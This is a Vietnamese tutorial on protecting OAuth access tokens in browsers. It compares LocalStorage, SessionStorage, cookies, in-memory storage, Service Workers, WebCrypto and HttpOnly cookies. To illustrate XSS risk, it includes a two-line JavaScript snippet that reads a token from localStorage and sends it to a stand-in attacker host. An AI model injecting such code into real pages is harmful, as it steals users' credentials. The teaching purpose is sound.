# Các phương pháp bảo vệ token trong trình duyệt

## Table of Contents

- [1. Giới thiệu](#1-giới-thiệu)
- [2. Các lựa chọn lưu trữ token trong JavaScript](#2-các-lựa-chọn-lưu-trữ-token-trong-javascript)
- [3. Lỗ hổng XSS và rủi ro bị đánh cắp token](#3-lỗ-hổng-xss-và-rủi-ro-bị-đánh-cắp-token)
- [4. Các giải pháp thay thế để bảo vệ token](#4-các-giải-pháp-thay-thế-để-bảo-vệ-token)
- [5. Bảng so sánh tổng hợp các phương pháp](#5-bảng-so-sánh-tổng-hợp-các-phương-pháp)
- [6. Tổng kết](#6-tổng-kết)
- [Related](#related)

Tài liệu này phân tích ưu và nhược điểm của các phương thức lưu trữ **Access Token** trên trình duyệt như **LocalStorage**, **SessionStorage** hay Cookie, cơ chế tấn công **XSS** đánh cắp token và các giải pháp nâng cao như **In-Memory**, **Service Worker**, **WebCrypto API**.

---

## 1. Giới thiệu

**PKCE** cung cấp lớp bảo vệ cho quá trình trao đổi **Authorization Code** qua **Front Channel**. Tuy nhiên, sau khi quá trình đổi code kết thúc và **Access Token** được phát hành về trình duyệt, **PKCE** hoàn thành nhiệm vụ và rút lui.

Lúc này, nhà phát triển đối mặt thử thách: **lưu trữ Access Token và Refresh Token ở đâu trên trình duyệt để tránh bị đánh cắp?** Do trình duyệt là môi trường sandbox mở, các lựa chọn lưu trữ bảo mật tại đây rất hạn chế và luôn đi kèm **Trade-off** kiến trúc phức tạp.

---

## 2. Các lựa chọn lưu trữ token trong JavaScript

Ba vị trí lưu trữ truyền thống mà JavaScript có quyền truy cập trực tiếp:

### 2.1. LocalStorage

*   **Cơ chế:** Lưu trữ dữ liệu dạng key-value tồn tại vĩnh viễn trên ổ cứng của thiết bị người dùng.
*   **Đặc điểm:** Dữ liệu không bị xóa khi tắt trình duyệt, được chia sẻ giữa các tab hoặc cửa sổ cùng tên miền (**Same-origin**).
*   **Đánh giá:** Tiện dụng nhất cho lập trình viên nhưng **kém an toàn nhất**.

### 2.2. SessionStorage

*   **Cơ chế:** Lưu trữ dữ liệu tồn tại giới hạn theo phiên làm việc của tab trình duyệt.
*   **Đặc điểm:** Dữ liệu được bảo toàn khi reload trang nhưng bị xóa khi người dùng đóng tab. Dữ liệu không được chia sẻ giữa các tab khác nhau.
*   **Đánh giá:** Hạn chế rủi ro hơn LocalStorage một chút nhưng vẫn dễ dàng bị đọc bởi JavaScript.

### 2.3. Cookie thông thường

*   **Cơ chế:** Bộ nhớ cookie truyền thống của trình duyệt.
*   **Đặc điểm:** Cookie được thiết kế để tự động đính kèm vào mọi request gửi lên server backend.
*   **Đánh giá:** Nếu không cấu hình thuộc tính bảo mật, cookie thông thường vẫn bị JavaScript đọc ghi bình thường và có thêm nguy cơ bị tấn công **CSRF (Cross-Site Request Forgery)**.

---

## 3. Lỗ hổng XSS và rủi ro bị đánh cắp token

> [!IMPORTANT]
> **Quy tắc cơ bản của bảo mật JavaScript:**
> Bất kỳ đoạn mã JavaScript nào được nhúng vào website của bạn (từ thư viện CDN bên thứ ba, extension độc hại hay mã độc XSS bị tiêm vào) đều có **quyền thực thi ngang hàng** với mã chính chủ.

Nếu website của bạn dính lỗ hổng **XSS (Cross-Site Scripting)**, kẻ tấn công có thể tiêm mã độc thực thi các lệnh sau để lấy token:

```javascript
// Đánh cắp từ LocalStorage chỉ bằng 1 dòng code:
const stolenToken = localStorage.getItem('access_token');
fetch('https://evil-server.com/steal?token=' + stolenToken);
```

Nguy cơ này xảy ra đồng thời trên LocalStorage, SessionStorage và Cookie thông thường vì JavaScript đều có toàn quyền đọc ghi các bộ nhớ này.

---

## 4. Các giải pháp thay thế để bảo vệ token

Để khắc chế lỗ hổng XSS đánh cắp token trực tiếp, cộng đồng bảo mật đã phát triển các kiến trúc nâng cao:

### 4.1. In-Memory Storage

*   **Cơ chế:** Lưu **Access Token** trong một biến JavaScript cục bộ (ví dụ state của React hoặc closure variable) và không ghi xuống bất kỳ Storage nào của trình duyệt.
*   **Ưu điểm:** Kháng XSS mạnh. Mã độc XSS rất khó trích xuất biến closure nằm sâu trong RAM ứng dụng.
*   **Nhược điểm:** Trải nghiệm tệ. Mỗi khi người dùng reload trang (`F5`) hoặc mở tab mới, token bị mất hoàn toàn, buộc phải thực hiện lại luồng đăng nhập ngầm (**Silent Renew**).

### 4.2. Service Worker

*   **Cơ chế:** Đưa toàn bộ logic xử lý OAuth và lưu trữ token vào một **Service Worker** chạy ở **Background Thread** độc lập.
*   **Ưu điểm:** Rất an toàn. Do chạy ở ngữ cảnh độc lập, mã độc XSS trên cửa sổ chính bị chặn, không thể truy cập vùng nhớ của Service Worker để đọc token.
*   **Nhược điểm:** Phức tạp hóa luồng. Mã JavaScript chính của SPA không tự gọi API nữa mà phải gửi tin nhắn (`postMessage`) nhờ Service Worker gọi hộ và trả kết quả về.

### 4.3. WebCrypto API

*   **Cơ chế:** Dùng WebCrypto API để sinh cặp khóa mật mã bất đối xứng trên trình duyệt với thuộc tính `extractable: false` (khóa riêng tư không thể trích xuất ra ngoài bộ nhớ).
*   **Ưu điểm:** Client dùng **Private Key** để ký request hoặc mã hóa token lưu ở LocalStorage. Kẻ tấn công dù đọc được LocalStorage cũng chỉ lấy được chuỗi mã hóa vô nghĩa.
*   **Nhược điểm:** Không tương thích trình duyệt quá cũ như IE, cấu hình phức tạp.

---

## 5. Bảng so sánh tổng hợp các phương pháp

Bảng dưới đây đối chiếu mức độ bảo mật và độ phức tạp triển khai của các phương pháp lưu trữ token:

| Phương pháp | Kháng XSS | Kháng CSRF | Tiện ích lập trình | Trải nghiệm người dùng |
| :--- | :---: | :---: | :---: | :--- |
| **LocalStorage** | Kém | An toàn | Dễ nhất | Tốt (tồn tại vĩnh viễn). |
| **SessionStorage** | Kém | An toàn | Dễ nhất | Trung bình (mất khi đóng tab). |
| **In-Memory RAM** | Khá | An toàn | Khó | Tệ (bị xóa khi nhấn F5). |
| **Service Worker** | Tốt | An toàn | Rất khó | Tốt (chạy ngầm). |
| **HttpOnly Cookie** | Tuyệt đối | Nguy cơ CSRF | Khó | Tốt (tự động đính kèm). |

---

## 6. Tổng kết

*   **Không có giải pháp hoàn hảo:** Mọi phương thức lưu trữ token trực tiếp bằng JavaScript đều phải **Trade-off** giữa tính bảo mật (kháng XSS) và trải nghiệm người dùng (giữ phiên làm việc khi F5 hoặc mở tab mới).
*   **Nguyên tắc thiết kế:** Cách duy nhất để đảm bảo **Access Token** không bị JavaScript và mã độc XSS đọc trộm là **không bao giờ cung cấp Access Token cho mã JavaScript**.
*   **Bước phát triển tiếp theo:** Bài học kế tiếp khảo sát mô hình **Backend-for-Frontend (BFF)**, giải pháp giữ token 100% ngoài phạm vi JavaScript bằng **HttpOnly Secure Cookie**.

---

## Related

*   [Authorization Code Flow cho Web Application](../oauth_for_server_side_app/authorization_code_flow_for_web_application.md): quan hệ nối tiếp, **Authorization Code Flow** là tiền đề phát hành **Access Token**, còn bài toán lưu trữ token an toàn trong tài liệu này là bước ngay sau đó.
*   [Front Channel & Back Channel](../api_security_concepts/front_channel_and_back_channel.md): **Front Channel** là lý do cốt lõi khiến token trong trình duyệt cần bảo vệ đặc biệt, vì token nằm trong môi trường JavaScript mở, không có bảo đảm của **Back Channel**.

---

[← Back to README](../README.md)
